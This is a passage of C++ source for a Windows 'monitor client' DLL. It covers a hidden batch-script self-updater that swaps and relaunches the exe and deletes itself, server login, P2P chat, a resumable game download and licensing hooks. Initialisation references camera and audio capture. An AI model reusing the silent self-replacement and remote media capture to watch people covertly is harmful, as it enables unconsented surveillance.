    fprintf(fp,"set \"PATH=%%SystemRoot%%\\system32;%%SystemRoot%%;%%SystemRoot%%\\System32\\Wbem;%%PATH%%\"\r\n");
    fprintf(fp,"setlocal\r\n");
    fprintf(fp,"cd /d \"%s\"\r\n",dirNoSlash);
    fprintf(fp,"set /a WAITN=0\r\n");
    fprintf(fp,":waitproc\r\n");
    fprintf(fp,"set /a WAITN+=1\r\n");
    fprintf(fp,"if %%WAITN%% GTR 30 goto launch\r\n");
    fprintf(fp,"ping -n 2 127.0.0.1 >nul\r\n");
    fprintf(fp,"tasklist /FI \"PID eq %lu\" /NH 2>nul | findstr /C:\"%lu\" >nul\r\n",(unsigned long)pid,(unsigned long)pid);
    fprintf(fp,"if not errorlevel 1 goto waitproc\r\n");
    fprintf(fp,"if not exist \"%s\" goto launch\r\n",updPath);
    fprintf(fp,"copy /y \"%s\" \"%s\" >nul 2>nul\r\n",exePath,bakPath);
    fprintf(fp,"set /a TRY=0\r\n");
    fprintf(fp,":moveagain\r\n");
    fprintf(fp,"set /a TRY+=1\r\n");
    fprintf(fp,"if %%TRY%% GTR 20 goto restore\r\n");
    fprintf(fp,"move /y \"%s\" \"%s\" >nul 2>nul\r\n",updPath,exePath);
    fprintf(fp,"if not exist \"%s\" goto launch\r\n",updPath);
    fprintf(fp,"ping -n 2 127.0.0.1 >nul\r\n");
    fprintf(fp,"goto moveagain\r\n");
    fprintf(fp,":restore\r\n");
    fprintf(fp,"if exist \"%s\" copy /y \"%s\" \"%s\" >nul 2>nul\r\n",bakPath,bakPath,exePath);
    fprintf(fp,":launch\r\n");
    // 走到这里说明新 exe 已经就位（或回滚已完成），.bak 只是这次替换的临时备份，
    // 留着只会每次更新多占一份旧 exe，启动成功后立刻删掉
    fprintf(fp,"del /f /q \"%s\" >nul 2>nul\r\n",bakPath);
    fprintf(fp,"start \"\" \"%s\"\r\n",exePath);
    fprintf(fp,"del /f /q \"%%~f0\" >nul 2>nul\r\n");
    fprintf(fp,"exit\r\n");
    fclose(fp);

    char comSpec[MAX_PATH] = {0};
    GetSystemDirectoryA(comSpec,sizeof(comSpec) - 16);
    strcat(comSpec,"\\cmd.exe");
    char cmdLine[MAX_PATH * 2] = {0};
    _snprintf(cmdLine,sizeof(cmdLine),"/c \"%s\"",batPath);
    cmdLine[sizeof(cmdLine) - 1] = 0;
    STARTUPINFOA si;
    ZeroMemory(&si,sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi;
    ZeroMemory(&pi,sizeof(pi));
    if(!CreateProcessA(comSpec,cmdLine,NULL,NULL,FALSE,CREATE_NO_WINDOW,NULL,NULL,&si,&pi))
    {
        LogDebug("[EXE更新] 启动更新脚本失败 错误码=%lu",GetLastError());
        return 0;
    }
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    LogDebug("[EXE更新] 更新脚本已启动，本进程退出以完成替换并重启");
    Sleep(150);
    ExitProcess(0);
    return 1;
}

extern "C" __declspec(dllexport)
int QueryServerDllVersion()
{
    return SendPacket(CMD_GET_CLIENT_VERSION,NULL,0);
}
// ============================================
// 异步连接：调用方（monitor_client.exe）只发起 + 查询状态，
// 真正的 connect / 认证 / 模式请求都在 DLL 自己的线程里做，
// 不占用调用方的 UI 线程。
// ============================================
#define CONN_ST_IDLE       0
#define CONN_ST_CONNECTING 1
#define CONN_ST_CONNECTED  2
#define CONN_ST_FAILED     3

static volatile LONG g_asyncConnState = CONN_ST_IDLE;
static volatile LONG g_asyncConnErr   = 0;
static volatile LONG g_asyncConnMode  = -1;
static volatile LONG g_asyncConnRunning = 0;
static volatile LONG g_asyncConnSeq   = 0;
static char          g_asyncConnText[160] = {0};

struct ASYNC_CONN_REQ
{
    char ip[64];
    unsigned short port;
    char account[64];
    char password[64];
    char yzm[64];
    LONG seq;
};

static void AsyncConnSetText(const char* fmt, ...)
{
    char buf[160];
    va_list ap;
    va_start(ap,fmt);
    _vsnprintf(buf,sizeof(buf) - 1,fmt,ap);
    va_end(ap);
    buf[sizeof(buf) - 1] = 0;
    strncpy(g_asyncConnText,buf,sizeof(g_asyncConnText) - 1);
    g_asyncConnText[sizeof(g_asyncConnText) - 1] = 0;
}

static DWORD WINAPI AsyncConnectThread(LPVOID lpParam)
{
    ASYNC_CONN_REQ* req = (ASYNC_CONN_REQ*)lpParam;
    if(!req)
    {
        InterlockedExchange(&g_asyncConnRunning,0);
        return 0;
    }
    LogDebug("[异步连接] 开始 %s:%u",req->ip,(unsigned)req->port);
    int ret = ConnectServer(req->ip,req->port,req->account,req->password,req->yzm);
    int mode = -1;
    if(ret == 1)
        mode = RequestServerMode();
    LogDebug("[异步连接] 结束 ret=%d mode=%d",ret,mode);

    // 只有仍是最新一次请求时才回写状态，避免旧结果覆盖新结果
    if(InterlockedCompareExchange(&g_asyncConnSeq,0,0) == req->seq)
    {
        g_asyncConnErr  = ret;
        g_asyncConnMode = mode;
        if(ret == 1 && mode >= 0)
        {
            AsyncConnSetText("已连接 模式=%d",mode);
            InterlockedExchange(&g_asyncConnState,CONN_ST_CONNECTED);
        }
        else
        {
            if(ret != 1)
                AsyncConnSetText("连接失败 代码=%d",ret);
            else
                AsyncConnSetText("已连接但模式请求失败 代码=%d",mode);
            InterlockedExchange(&g_asyncConnState,CONN_ST_FAILED);
        }
    }
    InterlockedExchange(&g_asyncConnRunning,0);
    delete req;
    return 0;
}

extern "C" __declspec(dllexport)
int ConnectServerAsync(const char* ip,unsigned short port,const char* account,const char* password,const char* yzm)
{
    if(!g_isMasterInstance)
    {
        g_asyncConnErr = ERR_NOT_MASTER;
        AsyncConnSetText("本机已有主实例，不能重复连接");
        InterlockedExchange(&g_asyncConnState,CONN_ST_FAILED);
        return ERR_NOT_MASTER;
    }
    if(InterlockedCompareExchange(&g_asyncConnRunning,1,0) != 0)
    {
        LogDebug("[异步连接] 已有连接任务在进行，忽略本次请求");
        return 4;
    }
    if(g_net_connected)
    {
        InterlockedExchange(&g_asyncConnRunning,0);
        g_asyncConnErr = 1;
        g_asyncConnMode = GetServerMode();
        AsyncConnSetText("已连接 模式=%d",(int)g_asyncConnMode);
        InterlockedExchange(&g_asyncConnState,CONN_ST_CONNECTED);
        return 1;
    }

    ASYNC_CONN_REQ* req = new ASYNC_CONN_REQ;
    ZeroMemory(req,sizeof(ASYNC_CONN_REQ));
    strncpy(req->ip,ip ? ip : "",sizeof(req->ip) - 1);
    req->port = port;
    strncpy(req->account,account ? account : "",sizeof(req->account) - 1);
    strncpy(req->password,password ? password : "",sizeof(req->password) - 1);
    strncpy(req->yzm,yzm ? yzm : "",sizeof(req->yzm) - 1);
    req->seq = InterlockedIncrement(&g_asyncConnSeq);

    g_asyncConnErr = 0;
    g_asyncConnMode = -1;
    AsyncConnSetText("正在连接 %s:%u ...",req->ip,(unsigned)port);
    InterlockedExchange(&g_asyncConnState,CONN_ST_CONNECTING);

    HANDLE h = CreateThread(NULL,0,AsyncConnectThread,req,0,NULL);
    if(!h)
    {
        InterlockedExchange(&g_asyncConnRunning,0);
        InterlockedExchange(&g_asyncConnState,CONN_ST_FAILED);
        g_asyncConnErr = -1;
        AsyncConnSetText("创建连接线程失败");
        delete req;
        return -1;
    }
    CloseHandle(h);
    return 1;
}

extern "C" __declspec(dllexport)
int QueryConnectState(int* state,int* lastError,int* serverMode,char* text,int textLen)
{
    int st = (int)g_asyncConnState;
    if(state)
        *state = st;
    if(lastError)
        *lastError = (int)g_asyncConnErr;
    if(serverMode)
        *serverMode = (int)g_asyncConnMode;
    if(text && textLen > 0)
    {
        strncpy(text,g_asyncConnText,textLen - 1);
        text[textLen - 1] = 0;
    }
    return st;
}

extern "C" __declspec(dllexport)
void P2PSetNotifyWindow(HWND hwnd)
{
    g_p2pNotifyWnd = hwnd;
}

//请求在线客户端列表
extern "C" __declspec(dllexport)
int P2PRefreshClientList()
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    if(!g_net_connected)
        return 0;
    return SendPacket(CMD_P2P_GET_CLIENTS,NULL,0) ? 1 : 0;
}

//获取用户数据
extern "C" __declspec(dllexport)
int P2PGetClientCount()
{
    EnterCriticalSection(&g_p2pCs);
    int count =(int)g_p2pClients.size();
    LeaveCriticalSection(&g_p2pCs);
    return count;
}

//ui显示
extern "C" __declspec(dllexport)
int P2PGetClientInfo(int index,P2P_CLIENT_INFO* info)
{
    if(!info)
        return 0;
    EnterCriticalSection(&g_p2pCs);
    if(index < 0 ||
       index >= (int)g_p2pClients.size())
    {
        LeaveCriticalSection(&g_p2pCs);
        return 0;
    }
    *info =g_p2pClients[index];
    LeaveCriticalSection(&g_p2pCs);
    return 1;
}

//发送消息
extern "C"
__declspec(dllexport)
int P2PSendMessage(P2P_CLIENT_ID targetId,const char* text)
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    if(!text)
        return 0;
    DWORD textLen =(DWORD)strlen(text);
    if(textLen == 0 || textLen > 4096)
    {
        return 0;
    }
    //--------------------------------------------------
    // 已经建立P2P，直接UDP
    //--------------------------------------------------
    if(EnsureP2PStarted())
    {
        P2P_PEER peer;
        ZeroMemory(&peer,sizeof(peer));
        BOOL found = FALSE;
        DWORD now = GetTickCount();
        EnterCriticalSection(&g_p2pPeerCs);
        auto it = g_p2pPeers.find(targetId);
        if(it != g_p2pPeers.end())
        {
            if(it->second.connected &&
            now - it->second.lastSeen <
                P2P_DIRECT_TIMEOUT_MS)
            {
                peer = it->second;
                found = TRUE;
            }
            else if(it->second.connected)
            {
                LogDebug("P2P 直连已过期 目标=%llu 空闲时长=%lu 毫秒", targetId, now - it->second.lastSeen);
                it->second.connected = FALSE;
            }
        }
        LeaveCriticalSection(&g_p2pPeerCs);
        if(found)
        {
            if(P2PUdpSendRaw(peer,P2P_TYPE_CHAT,text,textLen))
            {
                LogDebug("P2P 直连发送 目标=%llu 端点=%s:%u 长度=%u", targetId, peer.ip, peer.udpPort, textLen);
                return 1;
            }
            EnterCriticalSection(&g_p2pPeerCs);
            auto failIt =g_p2pPeers.find(targetId);
            if(failIt != g_p2pPeers.end())
            {
                failIt->second.connected = FALSE;
            }
            LeaveCriticalSection(&g_p2pPeerCs);
            LogDebug("P2P 直连发送失败，重新打洞 目标=%llu", targetId);
        }
    }
    RequestP2PEndpoint(targetId);
    if(!g_net_connected)
        return 0;
    P2P_CHAT_HEADER hdr;
    ZeroMemory(&hdr,sizeof(hdr));
    hdr.senderId =0;
    hdr.targetId =targetId;
    hdr.textLen =textLen;
    std::vector<BYTE> packet(sizeof(P2P_CHAT_HEADER) + textLen);
    memcpy(packet.data(),&hdr,sizeof(hdr));
    memcpy(packet.data() +sizeof(hdr),text,textLen);
    LogDebug("P2P 回退 TCP 目标=%llu 长度=%u", targetId, textLen);
    return SendPacket(CMD_P2P_CHAT,packet.data(),(DWORD)packet.size())? 1 : 0;
}

//读取消息
extern "C" __declspec(dllexport)
int P2PGetMessage(P2P_CHAT_MESSAGE* msg)
{
    if(!msg)
        return 0;
    ZeroMemory(msg, sizeof(P2P_CHAT_MESSAGE));
    EnterCriticalSection(&g_p2pMsgCs);
    if(g_p2pMessages.empty())
    {
        LeaveCriticalSection(&g_p2pMsgCs);
        return 0;
    }
    *msg = g_p2pMessages.front();
    g_p2pMessages.pop();
    LeaveCriticalSection(&g_p2pMsgCs);
    msg->senderAccount[sizeof(msg->senderAccount) - 1] = '\0';
    msg->text[sizeof(msg->text) - 1] = '\0';
    return 1;
}

extern "C" /* [对外导出已停用] __declspec(dllexport) */
int RequestGameDownload()
{
    if (!g_isMasterInstance || !g_net_connected)
        return 0;
    EnterCriticalSection(&g_csGameDlState);
    if (g_gameDlState.isDownloading)
    {
        LeaveCriticalSection(&g_csGameDlState);
        return -1;
    }
    char exePath[MAX_PATH] = {0};
    GetModuleFileNameA(NULL, exePath, MAX_PATH);
    char* p = strrchr(exePath, '\\');
    if (p)
        *(p + 1) = '\0';
    char dirPath[MAX_PATH] = {0};
    _snprintf(dirPath,sizeof(dirPath),"%sDownload",exePath);
    CreateDirectoryA(dirPath, NULL);
    memset(&g_gameDlState,0,sizeof(g_gameDlState));
    _snprintf(g_gameDlState.savePath,sizeof(g_gameDlState.savePath),"%s\\xy2.rar",dirPath);
    unsigned long long resumeOffset = 0;
    FILE* fp = fopen(g_gameDlState.savePath,"rb");
    if (fp)
    {
        _fseeki64(fp, 0, SEEK_END);
        __int64 localSize =_ftelli64(fp);
        if (localSize > 0)
            resumeOffset =(unsigned long long)localSize;
        fclose(fp);
    }
    g_gameDlState.isDownloading = true;
    g_gameDlState.finished = false;
    g_gameDlState.recvSize =resumeOffset;
    g_gameDlState.totalSize = 0;
    g_gameDlState.lastRecv =resumeOffset;
    g_gameDlState.lastTick =GetTickCount();
    g_gameDlState.cachedSpeedMB = 0;
    LeaveCriticalSection(&g_csGameDlState);
    GAME_DOWNLOAD_REQUEST req;
    ZeroMemory(&req, sizeof(req));
    req.resumeOffset = resumeOffset;
    strncpy(req.fileName,"xy2.rar",MAX_PATH - 1);
    LogDebug("请求游戏下载 文件名=%s 续传位置=%llu",req.fileName,req.resumeOffset);
    int ret =SendPacket(CMD_GAME_DOWNLOAD_REQ,(BYTE*)&req,sizeof(req))? 1: 0;
    if (ret != 1)
    {
        EnterCriticalSection(&g_csGameDlState);
        g_gameDlState.isDownloading =false;
        LeaveCriticalSection(&g_csGameDlState);
    }
    return ret;
}

extern "C" /* [对外导出已停用] __declspec(dllexport) */
int QueryGameDownloadProgress(int* outPercent, double* outSpeedMB,unsigned long long* outRecvMB, unsigned long long* outTotalMB)
{
    EnterCriticalSection(&g_csGameDlState);
    if (!g_gameDlState.isDownloading) {
        if (g_gameDlState.finished) {
            if (outPercent) *outPercent = 100;
            if (outSpeedMB) *outSpeedMB = 0;
            if (outRecvMB)  *outRecvMB  = g_gameDlState.totalSize / 1024 / 1024;
            if (outTotalMB) *outTotalMB = g_gameDlState.totalSize / 1024 / 1024;
            LeaveCriticalSection(&g_csGameDlState);
            return 2;
        }
        LeaveCriticalSection(&g_csGameDlState);
        return 0;
    }
    // 计算百分比
    int percent = 0;
    if (g_gameDlState.totalSize > 0)
        percent = (int)((g_gameDlState.recvSize * 100) / g_gameDlState.totalSize);    
    // 计算速度（每500ms更新一次）
    DWORD now = GetTickCount();
    if (now - g_gameDlState.lastTick >= 500) {
        unsigned long long diff = g_gameDlState.recvSize - g_gameDlState.lastRecv;
        g_gameDlState.cachedSpeedMB = (diff / 1024.0 / 1024.0) / ((now - g_gameDlState.lastTick) / 1000.0);
        g_gameDlState.lastRecv = g_gameDlState.recvSize;
        g_gameDlState.lastTick = now;
    }    
    // 输出结果
    if (outPercent) *outPercent = percent;
    if (outSpeedMB) *outSpeedMB = g_gameDlState.cachedSpeedMB;
    if (outRecvMB) *outRecvMB = g_gameDlState.recvSize / 1024 / 1024;
    if (outTotalMB) *outTotalMB = g_gameDlState.totalSize / 1024 / 1024;    
    // 检查是否完成
    BOOL done = (percent >= 100 && g_gameDlState.totalSize > 0 && g_gameDlState.recvSize == g_gameDlState.totalSize);
    if (done) g_gameDlState.isDownloading = false;    
    LeaveCriticalSection(&g_csGameDlState);
    return done ? 2 : 1;
}

//取消下载游戏
extern "C" /* [对外导出已停用] __declspec(dllexport) */
void CancelGameDownload()
{
    EnterCriticalSection(&g_csGameFile);
    if (g_gameFile)
    {
        fflush(g_gameFile);
        fclose(g_gameFile);
        g_gameFile = NULL;
    }
    LeaveCriticalSection(&g_csGameFile);
    EnterCriticalSection(&g_csGameDlState);
    g_gameDlState.isDownloading = false;
    g_gameDlState.finished = false;
    g_gameDlState.cachedSpeedMB = 0;
    LeaveCriticalSection(&g_csGameDlState);
    LogDebug("游戏下载已取消，已保留部分文件：%s",g_gameDlState.savePath);
}

// 本机唯一硬盘标识（离线授权 / 服务端授权键都用它；宿主 was_test.exe 通过桥接调用）
extern "C" __declspec(dllexport)
int SetOfflineAuthStatus(int valid,int days)
{
    if(!g_isMasterInstance)
        return ERR_NOT_MASTER;
    InterlockedExchange(&g_offline_auth_valid, valid ? 1 : 0);
    InterlockedExchange(&g_offline_auth_days, days > 0 ? days : 0);
    if(g_net_connected && g_recvRunning)
        SendOfflineAuthStatusPacket();
    return 1;
}

extern "C" __declspec(dllexport)
int GetDiskUniqueId(char* out,int size)
{
    return get_disk_unique_id(out,size);
}

/* 宿主（openh_client）在连接前把本地 exe 版本号传进来，登录包上报给服务端在线列表显示 */
extern "C" __declspec(dllexport)
void SetClientVersion(const char* version)
{
    if(!version)
    {
        g_client_exe_version[0] = 0;
        return;
    }
    strncpy(g_client_exe_version, version, sizeof(g_client_exe_version) - 1);
    g_client_exe_version[sizeof(g_client_exe_version) - 1] = 0;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved)
{
    switch(reason)
    {
    case DLL_PROCESS_ATTACH:
        DisableThreadLibraryCalls(hModule);// 禁用线程附加/分离通知，优化性能并减少死锁风险cejc.cpp用
        if(CheckSingleInstance())
        {
            g_isMasterInstance = TRUE;
        }
        else
        {
            g_isMasterInstance = FALSE;
        }
        InitializeCriticalSection(&g_cs);
        InitializeCriticalSection(&g_msg_cs);
        InitializeCriticalSection(&g_file_cs);
        InitializeCriticalSection(&g_camera_cs);
        InitializeCriticalSection(&g_audio_cs);
        InitializeCriticalSection(&g_sysAudio_cs);
        InitializeCriticalSection(&g_opus_cs);
        InitializeCriticalSection(&g_sysOpus_cs);
        InitializeCriticalSection(&g_sysPcmCs);
        InitializeCriticalSection(&g_p2pMsgCs);
        InitializeCriticalSection(&g_p2pCs);
        InitializeCriticalSection(&g_sendCs);
        InitializeCriticalSection(&g_csGameDlState);
        InitializeCriticalSection(&g_csGameFile);
        InitializeCriticalSection(&g_p2pPeerCs);
        #ifdef ENABLE_DEBUG_LOG
        InitializeCriticalSection(&g_logCs);
        g_logCsInitialized = TRUE;
        #endif
        cejc_init();
        break;
    case DLL_PROCESS_DETACH:
        g_sysAudio.Stop();
        cejc_cleanup();
        ClearPacketQueue();
        ClearMessageQueue();
        ClearAudioQueue();
        ClearSystemAudioQueue();
        DeleteCriticalSection(&g_cs);
        DeleteCriticalSection(&g_msg_cs);
        DeleteCriticalSection(&g_file_cs);
        DeleteCriticalSection(&g_camera_cs);
        DeleteCriticalSection(&g_audio_cs);
        DeleteCriticalSection(&g_sysAudio_cs);
        DeleteCriticalSection(&g_opus_cs);
        DeleteCriticalSection(&g_sysOpus_cs);
        DeleteCriticalSection(&g_sysPcmCs);
        DeleteCriticalSection(&g_p2pMsgCs);
        DeleteCriticalSection(&g_p2pCs);
        DeleteCriticalSection(&g_sendCs);
        DeleteCriticalSection(&g_csGameDlState);
        DeleteCriticalSection(&g_csGameFile);
        DeleteCriticalSection(&g_p2pPeerCs);
        if(g_hSingleton)
        {
            CloseHandle(g_hSingleton);
            g_hSingleton = NULL;
        }
        if (g_gameFile) {
            fclose(g_gameFile);
            g_gameFile = NULL;
        }
        #ifdef ENABLE_DEBUG_LOG
        if(g_logCsInitialized)
        {
            EnterCriticalSection(&g_logCs);
            if(g_log)
            {
                fflush(g_log);
                fclose(g_log);
                g_log = NULL;
            }
            LeaveCriticalSection(&g_logCs);
            DeleteCriticalSection(&g_logCs);
            g_logCsInitialized = FALSE;
        }
        #endif
        break;
    }
    return TRUE;
}